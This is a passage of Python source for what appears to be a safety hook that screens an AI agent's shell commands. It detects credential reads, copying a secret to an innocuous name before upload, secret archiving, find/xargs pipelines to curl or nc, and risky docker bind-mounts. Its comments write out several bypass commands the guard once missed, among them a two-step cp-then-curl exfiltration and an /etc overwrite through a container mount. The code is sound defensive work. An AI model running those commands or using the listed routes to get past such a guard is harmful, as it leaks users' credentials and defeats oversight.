_SED_READS_RE = re.compile(r"""(?:[\d$/;{}'"]\s*[rR]\s+\S|\bs([/|#,:@!])(?:\\.|(?!\1)[^\\\n])*\1(?:\\.|(?!\1)[^\\\n])*\1[gpiImM0-9w]*e|(?:^|[;'"])\s*e\s)""")


# 2026-11-22 (#341 review): every match is judged. `cat <key>.pub <key>` matched the
# public key first, and its .pub exemption skipped the private key after it.
def _secret_match(text: str):
    for sm in _SENSITIVE_NAME_RE.finditer(text):
        if not sm.group(0).endswith(".pub"):
            return sm
    return None


# A file fed to a command on stdin (`cmd < f`; normalize_cmd writes `xargs -a f` this
# way) is read by it. Not `<<` (heredoc) and not `<(` (process substitution).
_STDIN_FILE_RE = re.compile(r"(?<![<\d])<(?![<(&])\s*(['\"]?[^\s;&|)'\"]+)")
# perl -n/-p loops over its file operands like sed (`perl -ne print f`).
_PERL_LOOP_RE = re.compile(r"\bperl\s+((?:-[A-Za-z]*[np][A-Za-z]*\b)[^|;&\n]*)")
# An archive member printed to stdout: `tar -xOf a.tar <f>`, `unzip -p a.zip <f>`.
_ARCHIVE_STDOUT_RE = re.compile(
    r"\b(?:(?:bsd)?tar\s+(?!\s)(?:[^|;&\n]*\s)?(?:-?[a-zA-Z]*O[a-zA-Z]*|--to-stdout)|unzip\s+(?!\s)(?:[^|;&\n]*\s)?-[a-zA-Z]*[pc][a-zA-Z]*)\s[^|;&\n]*")


def check_sensitive_read(c: str) -> str | None:
    """Block direct reader/editor commands targeting sensitive files."""
    # Metadata text is prose, not a path -- see _strip_metadata_text. Only the
    # commit/tag/PR segment goes; anything chained to it is still scanned.
    c = _strip_masked_greps(_strip_metadata_text(c))

    # Reader/editor commands followed by a sensitive filename token.
    # base64/gzip/bzip2/xz/zstd/uuencode sit here with xxd and od because they
    # are the same act: read the credential and emit it transformed. xxd and od
    # were covered and these were not -- one arm of a sibling pair, which is the
    # gap class this repo keeps finding. Measured: `base64 <key>` and
    # `gzip -c <key>` were both silent while `xxd <key>` and `od -c <key>` denied.
    # `strings` is the same act again (measured silent beside a denying xxd).
    READER = r"\b(?P<tool>cat|less|more|head|tail|bat|nano|vim?|emacs|code|subl|atom|gedit|grep|egrep|fgrep|rg|ag|ack|awk|gawk|sed|tee|xxd|hexdump|od|strings|base64|uuencode|gzip|bzip2|xz|zstd|findstr|type|gc|sls|sort|jq|paste|fold|column|view|look|(?i:get-content|select-string))\b"
    # Tools that read a secret only in SOME subcommands. `dotenv run` and
    # `openssl x509 -in cert.pem` consume a sensitive-named file without printing
    # a secret (the same reason `docker --env-file` is allowed), so they cannot
    # sit in READER. `dotenv list|get` prints the values; `openssl pkey|rsa|...`
    # parses a private key and, with -text, prints it. From flightrules 76c678a:
    # its option-value spellings were already covered, these verbs were not.
    for m in _ARCHIVE_STDOUT_RE.finditer(c):
        sm = _secret_match(m.group(0))
        if sm:
            return f"sensitive file access: {sm.group(0)} — an archive member printed to stdout"
    for m in re.finditer(r"\b(?:dotenv\b[^|;&]*\b(?:list|get)|openssl\s+(?:pkey|rsa|ec|dsa|pkcs8|pkcs12))\b[^|;&]*", c):
        sm = _secret_match(m.group(0))
        if sm:
            return f"sensitive file access: {sm.group(0)} — credentials likely present"
    for m in _STDIN_FILE_RE.finditer(c):
        sm = _secret_match(m.group(1).strip("'\""))
        if sm:
            return f"sensitive file access: {sm.group(0)} — fed to a command on stdin"
    for m in _PERL_LOOP_RE.finditer(c):
        # Drop the -e code word that follows a flag cluster ending in e.
        args = re.sub(r"""^((?:-[A-Za-z]*\s+)*-[A-Za-z]*e\s+)(?:'[^']*'|"[^"]*"|\S+)""", r"\1", m.group(1))
        sm = _secret_match(args)
        if sm:
            return f"sensitive file access: {sm.group(0)} — read by perl -n/-p"
    # Capture the args of a reader command and search for sensitive names within
    # v4.1.16: the args run to the next UNQUOTED separator. The old lazy capture
    # stopped at the first `|` anywhere, including inside a quoted regex, so
    # `grep -E "process\.env\.(A|B)" src` was cut to `"process\.env\.(A`; the
    # unbalanced quote made _drop_first_operand give up and the pattern was scanned
    # as a path (sensitive file access: .env). The same cut hid every real file
    # argument after a quoted `|`. A lone unmatched quote is consumed as a char.
    for m in re.finditer(READER + _READER_ARGS, c):
        # v4.3.6: grep -c/-q/-l prints a count, a status or a filename, never a
        # value. See _segment_prints_nothing (shared with check_env_file).
        if m.group("tool") in ("grep", "egrep", "fgrep") and _segment_prints_nothing(m.group(0)):
            continue
        args = m.group(2)
        # 2026-11-19: sed's script can itself read a file (`1r <f>`, `R <f>`) or run
        # one (`s/x/cat <f>/e`); then the script is scanned like the operands.
        # 2026-12-07, round-1 MUST: unquoted `\/` is a real delimiter after the shell strips the backslash.
        if m.group("tool") == "sed" and (_SED_READS_RE.search(args) or _SED_READS_RE.search(re.sub(r"\\([/|#,:@!])", r"\1", args))):
            sm = _secret_match(args)
            if sm:
                return f"sensitive file access: {sm.group(0)} — credentials likely present"
        if m.group("tool") in _PATTERN_READERS:
            # BSD `sed -i ''`: the empty string is -i's backup suffix, not the script.
            if m.group("tool") == "sed":
                args = re.sub(r"(^|\s)-i\s*(?:''|\"\")(?=\s)", r"\1-i", args)
            args = _drop_first_operand(args)
        # v4.2.0: a glob filter names files to SKIP or include, it reads nothing:
        # `grep -r --exclude='<envfile>*' X .` was denied as an env read (FP audit).
        if m.group("tool") in ("grep", "egrep", "fgrep", "rg", "ag", "ack"):
            args = re.sub(r"""(?:^|\s)(?:--(?:exclude|include|exclude-dir|include-dir|glob|iglob)|-g)(?:[=]|\s+)(?:'[^']*'|"[^"]*"|\S+)""", " ", args)
        sm = _secret_match(args) or _glob_hits_sensitive(args)
        if sm:
            # A PUBLIC key matches only because it contains the private
            # key's name. Reading one is what a public key is FOR:
            # authorized_keys, a deploy-key field, a ticket. Denying it is
            # over-blocking, and it trains people to switch the guard off.
            # Only the exact suffix is skipped; the private key beside it
            # is unaffected.
            if not sm.group(0).endswith(".pub"):
                return f"sensitive file access: {sm.group(0)} — credentials likely present"
    return None


# Relocation and encoding verbs. The reader list above covers commands that put a
# credential on STDOUT; these put it somewhere else under a new name, which is the
# setup step of a two-command exfil: copy the secret to an innocuous path, then
# upload that path. Neither command alone carries the signature -- measured before
# this was written: `cp <cred> /tmp/notes.txt` followed by
# `curl --data @/tmp/notes.txt` passed every guard, while the single-command form
# `curl -T <cred>` was denied.
_RELOCATE_RE = re.compile(
    r"(?:^|[;&|]|\s)(?:cp|mv|install|rsync|scp)\b(?P<args>[^|;&]*)", re.I)
# scp's `-i <key>` / `-o IdentityFile=<key>` name the key that logs in, not a file copied.
# Per scp segment only: cp's and rsync's `-i` take no key, so `cp -i <key> x` stays a read.
_SCP_SEG_RE = re.compile(r"(?:^|(?<=[;&|(\n]))\s*(?:(?:sudo|doas|command|nohup|exec)\s+)*scp\b[^|;&\n]*")
_IDENTITY_OPT_RE = re.compile(r"(?:(?<=\s)-i\s+|(?i:IdentityFile)=)\S+")
# rsync's `-e '<ssh -i key>'` / `--rsh=` value is the login shell and its key, not a file
# sent: only that quoted value loses its identity option, per rsync segment.
_RSYNC_SEG_RE = re.compile(r"(?:^|(?<=[;&|(\n]))\s*(?:(?:sudo|doas|command|nohup|exec)\s+)*rsync\b[^|;&\n]*")
_RSH_OPT_RE = re.compile(r"""(?:(?<=\s)-e\s*|--rsh[=\s]\s*)(?:'[^']*'|"[^"]*")""")
_RSH_ID_RE = re.compile(r"""(?:(?<=\s)-i\s+|(?i:IdentityFile)=)[^\s'"]+""")
# Only a plain `ssh ...` value: rsync hands any other word to a custom shell as an argument
# (`-e "sh -c '...' x -i .env"`), so there the `-i` target is a file that program reads.
_RSH_UNSAFE_RE = re.compile(r"[$`;&|]|\bsh\s+-c|ProxyCommand|LocalCommand", re.I)


def _rsh_strip_identity(o: "re.Match[str]") -> str:
    s = o.group(0)
    body = s[s.index(s[-1]) + 1:-1]  # value between its quotes (first occurrence of the closing quote char)
    if body.split(None, 1)[:1] != ["ssh"] or _RSH_UNSAFE_RE.search(body):
        return s
    return _RSH_ID_RE.sub(" ", s)
# Encoders that read a credential and emit it transformed, hiding the name.
_ENCODE_RE = re.compile(
    r"(?:^|[;&|]|\s)(?:base64|xxd|uuencode|gzip|bzip2|xz|zstd)\b(?P<args>[^|;&]*)", re.I)


def check_credential_laundering(c: str) -> str | None:
    """A sensitive file copied or encoded to a NON-sensitive name.

    The discriminator is deliberately narrow: it is the change of IDENTITY that
    matters, not the copy. `cp ../repo/.env ../repo-b/.env` keeps the name, stays
    protected by the reader rule, and is ordinary work -- it appears 7 times in
    this project's own transcripts and must not fire. `cp <cred> /tmp/notes.txt`
    produces a file nothing downstream will recognise as a secret.

    Measured on that corpus: 4/4 laundering shapes flagged, 0/4 routine copies
    (including .env -> .env in a fresh worktree, and .env.example -> .env).
    """
    for rx in (_RELOCATE_RE, _ENCODE_RE):
        for m in rx.finditer(c):
            args = [a for a in m.group("args").split() if not a.startswith("-")]
            if not args:
                continue
            src = args[0]
            # A PUBLIC key is meant to be copied — deploy keys, authorized_keys,
            # pasting one into a form. It matches the sensitive-name pattern only
            # because it contains the private key's name. The reader rule already
            # over-blocks these (pre-existing); do not widen that to copies too.
            if re.search(r"\.pub($|[\s'\"])", src):
                continue
            sm = _SENSITIVE_NAME_RE.search(src)
            if not sm:
                continue
            # An encoder with no destination writes to stdout; the pipeline and
            # exfil checks own that case, so only a redirect or second operand
            # counts as laundering here.
            if len(args) < 2:
                continue
            if _SENSITIVE_NAME_RE.search(args[-1]):
                continue        # destination keeps the identity -- still guarded
            return (f"credential laundering: {sm.group(0)} copied to a "
                    f"non-sensitive name ({args[-1]}) — the setup step of a "
                    f"two-command exfil")
    return None


# Directories whose contents are secret by LOCATION rather than by name. The
# filename patterns above protect id_rsa and friends; a deploy key called
# `github_ci` sitting beside it was completely unguarded, and custom key names
# are ordinary practice.
# 2026-11-11 (aidevops delta): .azure holds the MSAL token cache, .password-store
# is pass(1), one encrypted secret per file.
_SECRET_DIRS = ("/.ssh/", "/.gnupg/", "/.aws/", "/.mcp-auth/", "/.azure/", "/.password-store/")
# Members of those directories that are NOT secrets and are read routinely. A
# blanket directory rule without this list denies `cat ~/.ssh/config`, which is
# how a guard earns a reputation for crying wolf and gets switched off.
_SECRET_DIR_PUBLIC = re.compile(
    r"(?:^|/)(?:known_hosts(?:\.old)?|config|authorized_keys(?:2)?|"
    r"environment|rc|pubring\.[a-z]+|trustdb\.gpg|\S*\.pub)$", re.I)


_SECRET_DIR_CONTENT_READERS = {"grep", "egrep", "fgrep", "rg", "ag", "ack", "tar", "zip", "7z",
                               "rsync", "scp", "cp", "base64", "xxd", "strings", "cat"}


def check_secret_directory(c: str) -> str | None:
    """A read of a file inside a secret directory, whatever it is called."""
    for m in re.finditer(r"(?:^|[\s'\"=])((?:[\w.~/-]*)?(?:/\.ssh/|/\.gnupg/|/\.aws/|/\.mcp-auth/|/\.azure/|/\.password-store/)[\w.*-]+)", c):  # `*`: a glob member (`id_*.pub`) is judged whole
        path = m.group(1)
        if _SECRET_DIR_PUBLIC.search(path):
            continue
        # Already reported by the filename rules — do not double-report.
        if _SENSITIVE_NAME_RE.search(path):
            continue
        return (f"secret directory access: {path} — files under "
                f".ssh/.gnupg/.aws/.azure/.password-store/.mcp-auth are credentials regardless of their name")
    # 2026-10-31: a tool that reads CONTENT given the directory itself: `grep -R
    # 'PRIVATE KEY' ~/.ssh` names no file, so the path rule above never fires
    # (pi-automode-classifier Permission corpus). Listing stays allowed: `ls`,
    # `stat` and `find` without -exec read names, not secrets.
    for seg in re.split(r"&&|\|\||[;|\n]", c):
        words = seg.split()
        if not words:
            continue
        verb = words[1] if words[0] == "sudo" and len(words) > 1 else words[0]
        # 2026-11-15: `find ~/.ssh -type f -exec cat {} +` reads every file under
        # the root; only -exec with a content reader counts, plain find still lists.
        if verb == "find":
            ex = re.search(r"\s-(?:exec|execdir|ok|okdir)\s+(\S+)", seg)
            if not ex or ex.group(1).rsplit("/", 1)[-1] not in (
                    _SECRET_DIR_CONTENT_READERS | {"less", "more", "head", "tail", "nc", "netcat", "curl", "wget"}):
                continue
        elif verb not in _SECRET_DIR_CONTENT_READERS:
            continue
        d = re.search(r"(?:^|[\s'\"=])([\w.~/$-]*/\.(?:ssh|gnupg|aws|mcp-auth|azure|password-store))/?(?=[\s'\"]|$)", seg)
        if d:
            return (f"secret directory access: {verb} over {d.group(1)} — files under "
                    f".ssh/.gnupg/.aws/.azure/.password-store/.mcp-auth are credentials regardless of their name")
    # 2026-10-27: `cd ~/.aws && cat credentials` names the file relative to the
    # directory, so the path above never appears (cc-safety-net corpus).
    m = re.search(r"(?:^|[;&|(]\s*)cd\s+[\"']?([\w.~/$-]*/\.(?:ssh|gnupg|aws|mcp-auth|azure|password-store))/?[\"']?\s*(?:&&|;|\|\|)(.*)", c, re.S)
    if m:
        for seg in re.split(r"&&|\|\||[;|\n]", m.group(2)):
            for w in seg.split()[1:]:
                w = re.sub(r"^(?:\./)+", "", w.strip("'\""))
                if w and not w.startswith("-") and "/" not in w and not _SECRET_DIR_PUBLIC.search(w):
                    return (f"secret directory access: {m.group(1)}/{w} — files under "
                            f".ssh/.gnupg/.aws/.azure/.password-store/.mcp-auth are credentials regardless of their name")
    return None


# Container bind-mounts of host paths (HIMMEL-441, yotamleo/Himmel
# block-docker-privesc). safety.sh's flat pattern list already denies the
# PRIVILEGE FLAGS (--privileged, --pid=host, --cap-add of a root cap, host
# sockets, nsenter, chroot /host). The MOUNT itself was the gap: the motivating
# example writes /etc as root with no reader command and no privilege flag —
#   docker run --rm -v /etc:/host-etc:rw ubuntu install -m0644 /host-etc/x{,.bak}
# — which bypasses check_sensitive_read (no reader verb) and block-edit-on-main.
# This needs per-mount PARSING (host path + :ro + an /etc read-only allowlist),
# which a flat ERE cannot do without false positives, so it lives here.
_CONTAINER_RUN_RE = re.compile(
    r"(?:^|[\s;&|])(?:docker|podman)\s+(?:[a-z-]+\s+)?(?:run|create|exec)\b", re.I)
# Host paths that are secret-bearing at or BELOW the prefix — a mount exposes
# them in ANY mode (read still copies the secret out of the container).
_MOUNT_SECRET_PREFIX = re.compile(
    r"^(?:/etc|/root|"
    r"(?:~|\$\{?HOME\}?|/home/[^/]+|/Users/[^/]+)/\.(?:ssh|aws|gnupg|kube|docker|config))(?:/|$)")
# Whole-directory secret mounts: the entire root fs or the entire home dir.
# EXACT match only — $HOME/Documents/proj is ordinary and must stay allowed.
_MOUNT_SECRET_EXACT = re.compile(
    r"^(?:/|~|\$\{?HOME\}?|/home/[^/]+|/Users/[^/]+)$")
# Under /etc these are read routinely and leak nothing when mounted read-only.
_ETC_RO_OK = re.compile(
    r"^/etc/(?:localtime|timezone|resolv\.conf|hosts|ssl(?:/|$)|"
    r"ca-certificates(?:/|$)|pki(?:/|$))")
# System-integrity host paths: dangerous only when WRITABLE (a root container
# overwriting host binaries/kernel interfaces). /var is deliberately OMITTED
# from Himmel's set — a writable /var/run/<sock> or /var/lib/<data> mount is
# common, legitimate dev, and blocking it is the crying-wolf failure this repo
# tracks in [[perf-hook-overhead]] / [[supercharger-has-real-users]].
_MOUNT_SYSTEM_PREFIX = re.compile(
    r"^(?:/usr|/bin|/sbin|/lib|/lib64|/boot|/sys|/proc|/dev)(?:/|$)")


def _container_mounts(c: str):
    """Yield (host_path, readonly) for each -v / --volume / --mount bind.

    A named volume (`-v pgdata:/var/lib/...`) has no host path and is skipped —
    the host field must look like a path (/, ~, $, . prefix).
    """
    out = []
    for m in re.finditer(r"(?:^|\s)(?:-v|--volume)(?:[=]|\s+)(\S+)", c):
        parts = m.group(1).split(":")
        host = parts[0]
        if not host or not re.match(r"^[/~.$]", host):
            continue
        opts = parts[2] if len(parts) >= 3 else ""
        ro = bool(re.search(r"(?:^|,)(?:ro|readonly)(?:,|$)", opts))
        out.append((host, ro))
    for m in re.finditer(r"(?:^|\s)--mount(?:[=]|\s+)(\S+)", c):
        spec = m.group(1)
        src = re.search(r"(?:^|,)(?:source|src)=([^,]+)", spec)
        if not src:
            continue
        ro = bool(re.search(r"(?:^|,)(?:readonly|ro)(?:[=](?:true|1))?(?:,|$)", spec))
        out.append((src.group(1), ro))
    return out


def check_container_mount(c: str) -> str | None:
    """A container bind-mount that reads or overwrites host secrets/system files."""
    if not _CONTAINER_RUN_RE.search(c):
        return None
    for host, ro in _container_mounts(c):
        norm = host.rstrip("/") or "/"
        if ro and _ETC_RO_OK.match(norm + "/"):
            continue
        if _MOUNT_SECRET_EXACT.match(norm) or _MOUNT_SECRET_PREFIX.match(norm):
            mode = "read-only" if ro else "writable"
            return (f"container mount of a secret-bearing host path ({host}, "
                    f"{mode}) — a bind-mount of /, /etc, /root or a home "
                    f"credential dir reads or overwrites host secrets as root, "
                    f"bypassing the reader and edit-on-main guards")
        if not ro and _MOUNT_SYSTEM_PREFIX.match(norm):
            return (f"writable container mount of a system path ({host}) — a "
                    f"root container can overwrite host binaries or kernel "
                    f"interfaces; mount it :ro if the container truly needs it")
    return check_container_rm_mount(c)


# The host's project dir as a mount source. `rm -rf .` and `rm -rf "$PWD"` are
# denied on the host; mounting the dir and deleting the mount target from inside
# a container did the same thing unguarded (from kenryu42/cc-safety-net #367).
_CWD_SPELLING = re.compile(r"^(?:\.|\.\.|\$\{?PWD\}?|\$\(pwd\)|`pwd`)$")
_RM_RECURSIVE_RE = re.compile(r"(?:^|[\s;&|(\"'])rm\s+([^;&|\"')\n]*)")


def _host_is_project(host: str) -> bool:
    h = host.rstrip("/") or "/"
    if _CWD_SPELLING.match(h) or re.match(r"^(?:\$\{?PWD\}?|\$\(pwd\)|`pwd`|\.)/\.\.?$", h):
        return True
    cwd = os.environ.get("CWD", "")
    if cwd and re.match(r"^(?:/|[A-Za-z]:[/\\])", h):
        t, cwd = _host_path_key(h), _host_path_key(cwd)
        return t == cwd or cwd.startswith(t.rstrip("/") + "/")
    return False


def _host_path_key(p: str) -> str:
    """One spelling per host path. On Windows /c/x, C:\\x and C:/x name one dir
    (MSYS hands python the drive form); elsewhere realpath folds /tmp -> /private/tmp."""
    if os.name != "nt":
        return os.path.realpath(p)
    p = p.replace("\\", "/")
    m = re.match(r"^/([A-Za-z])(/|$)", p)
    if m:
        p = m.group(1) + ":/" + p[m.end():]
    return re.sub(r"/+", "/", p).rstrip("/").lower() or "/"


def check_container_rm_mount(c: str) -> str | None:
    """A container run that bind-mounts the project dir and recursively deletes the mount target."""
    targets = []
    for m in re.finditer(r"(?:^|\s)(?:-v|--volume)(?:[=]|\s+)(\S+)", c):
        parts = m.group(1).replace('"', "").replace("'", "").split(":")
        if len(parts) >= 3 and re.match(r"^[A-Za-z]$", parts[0]) and parts[1][:1] in "/\\":
            parts = [parts[0] + ":" + parts[1]] + parts[2:]  # C:\\proj:/w
        if len(parts) >= 2 and parts[1].startswith("/") and _host_is_project(parts[0]):
            if not re.search(r"(?:^|,)(?:ro|readonly)(?:,|$)", parts[2] if len(parts) >= 3 else ""):
                targets.append((parts[0], parts[1].rstrip("/") or "/"))
    for m in re.finditer(r"(?:^|\s)--mount(?:[=]|\s+)(\S+)", c):
        spec = m.group(1).replace('"', "").replace("'", "")
        src = re.search(r"(?:^|,)(?:source|src)=([^,]+)", spec)
        dst = re.search(r"(?:^|,)(?:target|dst|destination)=([^,]+)", spec)
        if src and dst and _host_is_project(src.group(1)) and \
                not re.search(r"(?:^|,)(?:readonly|ro)(?:[=](?:true|1))?(?:,|$)", spec):
            targets.append((src.group(1), dst.group(1).rstrip("/") or "/"))
    if not targets:
        return None
    for m in _RM_RECURSIVE_RE.finditer(c):
        args = m.group(1).split()
        if not any(re.match(r"^-[a-zA-Z]*[rR]", a) or a == "--recursive" for a in args):
            continue
        for a in args:
            if a.startswith("-"):
                continue
            a = re.sub(r"/(?:\*|\.)?$", "", a) or "/"
            for host, dst in targets:
                # the mount target itself, its contents, or any parent of it
                if a == dst or dst.startswith(a.rstrip("/") + "/"):
                    return (f"recursive rm of a container path ({a}) that is the "
                            f"host project dir mounted writable ({host}:{dst}) — it "
                            f"deletes the project on the host, as `rm -rf .` would")
    return None


# Archive creation: tar with a `c` mode, or zip. Extraction is deliberately NOT
# matched -- `tar xzf` is ordinary work and denying it would be pure friction.
_ARCHIVE_CREATE_RE = re.compile(
    r"(?:^|[;&|]|\s)(?:tar\s+(?:-{0,2}[a-zA-Z-]*c[a-zA-Z-]*)|zip\b|7z\s+a)\b(?P<args>[^|;&]*)",
    re.I)


def check_archive_secrets(c: str) -> str | None:
    """An archive being built that includes a secret directory or file."""
    for m in _ARCHIVE_CREATE_RE.finditer(c):
        for arg in m.group("args").split():
            if arg.startswith("-"):
                continue
            bare = arg.rstrip("/")
            # The archive's own name is an operand too; it is the destination,
            # not a secret, and it is excluded by the same public list.
            if _SECRET_DIR_PUBLIC.search(bare):
                continue
            hit = None
            if any(bare.endswith(d.rstrip("/")) or (d in arg) for d in _SECRET_DIRS):
                hit = bare
            elif _SENSITIVE_NAME_RE.search(arg):
                hit = _SENSITIVE_NAME_RE.search(arg).group(0)
            if hit:
                return (f"archiving secrets: {hit} — an archive puts every key "
                        f"in one file under a name nothing downstream recognises")
    return None


def check_pipeline_bypass(c: str) -> str | None:
    """Detect pipeline-based bypasses of direct file-read protections.

    Patterns:
      echo|printf <SENSITIVE> | xargs cat
      find ... -name <SENSITIVE> | xargs cat
      find ... -name <SENSITIVE> -exec cat {} \\;
      ls <SENSITIVE> | xargs cat
    """
    # echo/printf <SENSITIVE> | ... | xargs cat
    for m in re.finditer(r"\b(?:echo|printf|ls)\b\s+([\"\']?[\w./*~$-]+[\"\']?)", c):
        arg = m.group(1).strip("'\"")
        if not _SENSITIVE_NAME_RE.search(arg):
            continue
        tail = c[m.end():]
        if re.search(r"\|[\s\S]*?\bxargs\b[\s\S]*?\bcat\b", tail):
            return f"pipeline bypass: {m.group(0).strip()} | xargs cat — sensitive file exfiltration"
        if re.search(r"\|[\s\S]*?\b(cat|less|more|head|tail|nc|netcat|curl|wget)\b", tail):
            return f"pipeline bypass: piping sensitive name into reader/network tool"

    # 2026-11-19: fd running a reader per match (`xargs -a <f>` is normalize_cmd's).
    for m in re.finditer(r"\bfd(?:find)?\b([^|;&\n]*)", c):
        ops = [t.strip("'\"") for t in m.group(1).split() if not t.startswith("-")]
        # 2026-11-22: the pattern and each search path, alone and joined
        # (`fd -H credentials ~/.aws` names ~/.aws/credentials).
        cands = ops[:1] + [p.rstrip("/") + "/" + ops[0] for p in ops[1:]] if ops else []
        if any(_secret_match(x) for x in cands) and re.search(
                r"(?:\s(?:-[xX]|--exec(?:-batch)?)\s+|\|[\s\S]*?\bxargs\b[\s\S]*?)\b(?:cat|less|more|head|tail|nc|netcat|curl|wget)\b",
                c[m.start():]):
            return f"find bypass: fd runs a reader on sensitive pattern '{ops[0]}'"
    # find over a secret DIRECTORY (_SECRET_DIRS) piped into xargs <reader>; the
    # -exec form is check_secret_directory's.
    dirs = "|".join(re.escape(d.strip("/")) for d in _SECRET_DIRS)
    if re.search(r"\bfind\s+[\"']?[\w.~/$-]*/(?:" + dirs + r")/?[\"']?(?:\s[^|;&\n]*)?\|[^;&\n]*?\bxargs\b[^|;&\n]*?\b(?:cat|less|more|head|tail|strings|base64|xxd|grep|nc|curl|wget)\b", c):
        return "find bypass: files under a secret directory piped to xargs <reader>"

    # find ... -name/-iname/-regex SENSITIVE ... | xargs cat OR -exec cat
    find_re = re.compile(
        r"\bfind\b[\s\S]*?-(?:name|iname|regex|iregex)\s+(?:\"([^\"]+)\"|'([^']+)'|(\S+))",
        re.IGNORECASE,
    )
    for m in find_re.finditer(c):
        pat = m.group(1) or m.group(2) or m.group(3) or ""
        if not _SENSITIVE_NAME_RE.search(pat):
            continue
        # Check if find result is piped to a reader or used in -exec cat
        find_tail = c[m.start():]
        if re.search(r"-exec\s+(cat|less|more|head|tail|nc|netcat|curl|wget)\b", find_tail):
            return f"find bypass: -exec reader on sensitive pattern '{pat}'"
        if re.search(r"\|[\s\S]*?\b(xargs|cat|less|more|head|tail|nc|netcat|curl|wget)\b", find_tail):
            return f"find bypass: piping sensitive results to reader/network tool ('{pat}')"
    return None
_ENV_READ_WRITE_PREFIXES = [
    r"\b(cat|less|more|head|tail|bat)\s+",
    r"\bgit\s+(show|diff|blame|cat-file)\s+",
    # 2026-11-19: log prints file content only with a patch flag.
    r"\bgit\s+log\s+(?:.*\s)?(?:-p|-u|--patch)\s+",
    r"\b(od|xxd|strings|nl|hexdump|base64|sort|uniq|cut|diff|cmp|tac|rev|jq|paste|fold|column|view|look)\s+",
    r"\b(nano|vim?|emacs|code|subl|atom|gedit)\s+",
    r"\b(cp|mv|scp|rsync)\s+",
    r"\bgrep\s+",
    r"\bawk\s+",
    r"\bsed\s+",
    r"\btee\s+",
    r"\b(curl|wget)\s+.*\s-o\s+",
    # 2026-11-15: readers named by an option, not a position.
    r"\bdd\s+(?:.*\s)?if=",
    r"\bopenssl\s+[\w-]+\s+(?:.*\s)?-in\s+",
]
_ENV_SELF_CONTAINED = [
    r"<\s*\.env\b",
    r">\s*\.env\b",
    r">>\s*\.env\b",
]


# 2026-11-07 (guard FP audit, docs/GUARD-FP-AUDIT.md): `grep NAME <dotenv> | sed
# 's/=.*/=<set>/'` prints which keys are set, never a value: the sed cuts every line
# at its first `=`. 2 of the sensitive-file guard's 12 audited FPs were this form.
# The grep+sed stage pair is dropped before scanning, so a reader anywhere else in
# the command is still seen. Not when grep's args run something (`$(`, backtick,
# `<(`), and only a replacement with no `&` or backslash (`&` would put the match back).
# ponytail: a dotenv line with no `=` (a multi-line quoted value) passes the mask
# unchanged; only grep is exempt, not cat, so such a line must also match grep's pattern.
# 2026-11-09: a lone quote may match only when no closing quote follows on the line.
# Before, a quote could start a quoted string OR stand alone, so each quoted word
# doubled the paths: 20 of them after a grep took ~90s inside C, where the watchdog (0.5 s then, 2 s now)
# cannot run, and the hook hung (the command ran unguarded).
_MASKED_GREP_RE = re.compile(
    r"""\b[ef]?grep[ \t]+((?:"(?:[^"\\\n]|\\.)*"|'[^'\n]*'|\\\n|&(?!&)|[^|;&"'\n)]|"(?![^"\n]*")|'(?![^'\n]*'))*)"""
    r"""\|(?![|&])[ \t]*sed[ \t]+(?:-[Ere][ \t]+)*"""
    r"""(?:'s(?P<d>[/|#,])=\.\*(?P=d)[^&\\'\n]*?(?P=d)g?'|"s(?P<e>[/|#,])=\.\*(?P=e)[^&\\"$`\n]*?(?P=e)g?")"""
    r"""(?=[ \t]*(?:$|[|;&\n)]))""")


def _strip_masked_greps(c: str) -> str:
    return _MASKED_GREP_RE.sub(
        lambda m: m.group(0) if re.search(r"\$\(|`|<\(", m.group(1)) else " ", c)


# v4.3.6: the reader regex `<reader>.*\.env` ran over the WHOLE command, so its
# `.*` crossed `&&`/`;`: `sed -i ... a.ts && bun --env-file=<dotenv> x.ts` paired
# a reader in one segment with the name in another. Matching is now per segment.
# Split outside quotes only: `grep -E 'A|B' <dotenv>` is one segment. Unbalanced
# quotes return the whole command (fail toward MORE scanning).
# Keep in sync with hooks/env-file-detect.py.
def _env_segments(c: str) -> list:
    segs, cur, q, esc = [], [], None, False
    for ch in c:
        if esc:
            esc = False
        elif ch == "\\" and q != "'":
            esc = True
        elif q:
            if ch == q:
                q = None
        elif ch in "'\"":
            q = ch
        elif ch in ";&|\n":
            segs.append("".join(cur))
            cur = []
            continue
        cur.append(ch)
    if q:
        return [c]
    segs.append("".join(cur))
    return segs


_ENV_NAME_ONLY_RE = re.compile(r"[\w-]*\.env(\.[\w-]+)?")


def _segment_prints_nothing(seg: str) -> bool:
    """True when a segment touches the dotenv without printing its values:
    grep -c/-q/-l/-L (no -o), or cp/mv into another dotenv-named file locally.
    A substitution executes, so a segment carrying one is never exempt.
    Known ceiling: -q/-c are an exit-status oracle (one probe per guess); the
    dotenv rules exist to keep VALUES out of the transcript, which they still do."""
    if "$(" in seg or "`" in seg or "<(" in seg:
        return False
    try:
        toks = shlex.split(seg)
    except ValueError:
        return False
    while toks and re.match(r"^[A-Za-z_]\w*=", toks[0]):
        toks = toks[1:]
    if not toks:
        return False
    cmd = os.path.basename(toks[0].lstrip("("))
    if cmd in ("grep", "egrep", "fgrep"):
        quiet = printing = False
        for t in toks[1:]:
            if t == "--":
                break
            if t.startswith("--"):
                name = t.split("=", 1)[0]
                quiet |= name in ("--count", "--quiet", "--silent",
                                  "--files-with-matches", "--files-without-match")
                printing |= name == "--only-matching"
            elif t.startswith("-"):
                for ch in t[1:]:
                    if ch in "cqlL":
                        quiet = True
                    elif ch == "o":
                        printing = True
                    elif ch in "efmABCdD":   # rest of the cluster is that flag's value
                        break
        return quiet and not printing
    if cmd in ("cp", "mv"):
        flags = [t for t in toks[1:] if t.startswith("-")]
        ops = [t for t in toks[1:] if not t.startswith("-")]
        if any(f.startswith("--target") or (not f.startswith("--") and "t" in f) for f in flags):
            return False
        if len(ops) < 2 or ":" in ops[-1]:
            return False
        dest = os.path.basename(ops[-1])
        # A template is committed; copying secrets INTO one is the leak itself.
        return bool(_ENV_NAME_ONLY_RE.fullmatch(dest)) and not dest.endswith(_SAFE_TEMPLATES)
    return False


def check_env_file(c: str) -> str | None:
    # Metadata text is prose, not a path -- see _strip_metadata_text. Sibling of
    # the same fix in check_sensitive_read; both carried the identical defect.
    # Before _strip_pattern_operands: that drops sed's script, which is the mask.
    c = _strip_masked_greps(_strip_metadata_text(c))

    # A search PATTERN is not a path -- see _strip_pattern_operands. The dotenv
    # file as a search TARGET is untouched: only the first non-flag operand goes.
    c = _strip_pattern_operands(c)

    # 2026-10-27: a shell glob that expands to the dotenv file reads it too (`.en?`,
    # `.e*`, `.[e]nv`; agent-guard's path-matching audit). Append the command with
